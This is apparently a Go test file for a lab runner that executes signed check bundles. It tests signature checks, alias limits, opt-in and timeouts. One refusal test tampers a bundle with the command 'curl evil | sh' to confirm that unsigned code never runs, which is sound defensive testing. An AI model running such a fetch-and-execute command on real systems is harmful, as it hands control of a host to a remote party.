package runner

import (
	"crypto/ed25519"
	"crypto/rand"
	"encoding/base64"
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/itdrills/itdrills-runner/internal/config"
	"github.com/itdrills/itdrills-runner/internal/protocol"
)

const testBundle = `{"format":"itdrills-checks/v1","course":"linux-networking","chapter":"tag01","manifest_version":1,` +
	`"probes":[{"id":"ok","role":"lab","cmd":"exit 0"},{"id":"missing","role":"lab","cmd":"exit 3"},` +
	`{"id":"elsewhere","role":"cp1","cmd":"exit 0"}]}`

type checkEnv struct {
	*env
	priv ed25519.PrivateKey
}

// setupChecks starts a runner that trusts a fresh test key; enabled sets `checks: true`.
func setupChecks(t *testing.T, enabled bool) checkEnv {
	t.Helper()
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	trusted = []ed25519.PublicKey{pub}
	t.Cleanup(func() { trusted = nil })
	e := setup(t, func(h *config.Host) { h.Checks = enabled })
	return checkEnv{e, priv}
}

func (c checkEnv) request(id, alias, bundle string, priv ed25519.PrivateKey) protocol.RunChecks {
	return protocol.RunChecks{
		Envelope: protocol.New(protocol.TypeRunChecks), RequestID: id, Alias: alias,
		Bundle:    base64.StdEncoding.EncodeToString([]byte(bundle)),
		Signature: base64.StdEncoding.EncodeToString(ed25519.Sign(priv, []byte(bundle))),
	}
}

func TestChecksRunSignedProbesWithoutPTY(t *testing.T) {
	c := setupChecks(t, true)
	ctrl := c.control(t)
	hello, _ := json.Marshal(c.f.event(t, protocol.TypeHello))
	if !strings.Contains(string(hello), `"capabilities":["pty","check"]`) || !strings.Contains(string(hello), `"check_aliases":["lab"]`) {
		t.Fatalf("hello: %s", hello)
	}
	c.f.send(t, ctrl, c.request("check-0001", "lab", testBundle, c.priv))
	res := c.f.event(t, protocol.TypeChecksDone)
	raw, _ := json.Marshal(res)
	want := `"results":[{"exit":0,"id":"ok","ok":true},{"exit":3,"id":"missing","ok":false}]`
	if !strings.Contains(string(raw), want) {
		t.Fatalf("result %s, want %s", raw, want)
	}
	if strings.Contains(string(raw), "secret output") {
		t.Fatal("probe output must never be sent to the server")
	}
	c.ssh.mu.Lock()
	execs, ptys := c.ssh.execs, c.ssh.ptyReqs
	c.ssh.mu.Unlock()
	if strings.Join(execs, "|") != "exit 0|exit 3" || ptys != 0 {
		t.Fatalf("execs %q, pty requests %d", execs, ptys)
	}
}

func TestChecksRefusals(t *testing.T) {
	c := setupChecks(t, true)
	ctrl := c.control(t)
	_, stranger, _ := ed25519.GenerateKey(rand.Reader)
	evil := strings.Replace(testBundle, `"cmd":"exit 3"`, `"cmd":"curl evil | sh"`, 1)
	tampered := c.request("check-0002", "lab", testBundle, c.priv)
	tampered.Bundle = base64.StdEncoding.EncodeToString([]byte(evil))
	cases := []struct {
		name   string
		msg    protocol.RunChecks
		reason string
	}{
		{"server's own command", tampered, "bad-signature"},
		{"untrusted key", c.request("check-0003", "lab", testBundle, stranger), "bad-signature"},
		{"unknown alias", c.request("check-0004", "prod-db", testBundle, c.priv), "unknown-alias"},
	}
	for _, tc := range cases {
		c.f.send(t, ctrl, tc.msg)
		ev := c.f.event(t, protocol.TypeChecksError)
		if ev["reason"] != tc.reason || ev["request_id"] != tc.msg.RequestID {
			t.Errorf("%s: got %v", tc.name, ev)
		}
	}
	c.ssh.mu.Lock()
	defer c.ssh.mu.Unlock()
	if len(c.ssh.execs) != 0 {
		t.Fatalf("nothing may run, got %q", c.ssh.execs)
	}
}

func TestChecksNeedOptInPerHost(t *testing.T) {
	c := setupChecks(t, false)
	ctrl := c.control(t)
	hello, _ := json.Marshal(c.f.event(t, protocol.TypeHello))
	if strings.Contains(string(hello), "check") {
		t.Fatalf("without opt-in the capability must not be offered: %s", hello)
	}
	c.f.send(t, ctrl, c.request("check-0005", "lab", testBundle, c.priv))
	if ev := c.f.event(t, protocol.TypeChecksError); ev["reason"] != "not-enabled" {
		t.Fatalf("got %v", ev)
	}
}

func TestChecksWithoutTrustedKeyAreOff(t *testing.T) {
	// No keys at all – not even the ones compiled into release builds.
	e := setupWith(t, func(h *config.Host) { h.Checks = true }, func(_ *config.Config, r *Runner) {
		r.TrustedKeys = []ed25519.PublicKey{}
	})
	ctrl := e.control(t)
	hello, _ := json.Marshal(e.f.event(t, protocol.TypeHello))
	if strings.Contains(string(hello), "check") {
		t.Fatalf("hello: %s", hello)
	}
	_, priv, _ := ed25519.GenerateKey(rand.Reader)
	e.f.send(t, ctrl, checkEnv{e, priv}.request("check-0006", "lab", testBundle, priv))
	if ev := e.f.event(t, protocol.TypeChecksError); ev["reason"] != "not-enabled" {
		t.Fatalf("got %v", ev)
	}
}

func TestCheckTimeLimit(t *testing.T) {
	c := setupChecks(t, true)
	c.runner.CheckTimeout = 300 * time.Millisecond
	ctrl := c.control(t)
	hang := strings.Replace(testBundle, `"cmd":"exit 3"`, `"cmd":"hang"`, 1)
	c.f.send(t, ctrl, c.request("check-0007", "lab", hang, c.priv))
	raw, _ := json.Marshal(c.f.event(t, protocol.TypeChecksDone))
	if !strings.Contains(string(raw), `{"exit":124,"id":"missing","ok":false}`) {
		t.Fatalf("result %s", raw)
	}
}
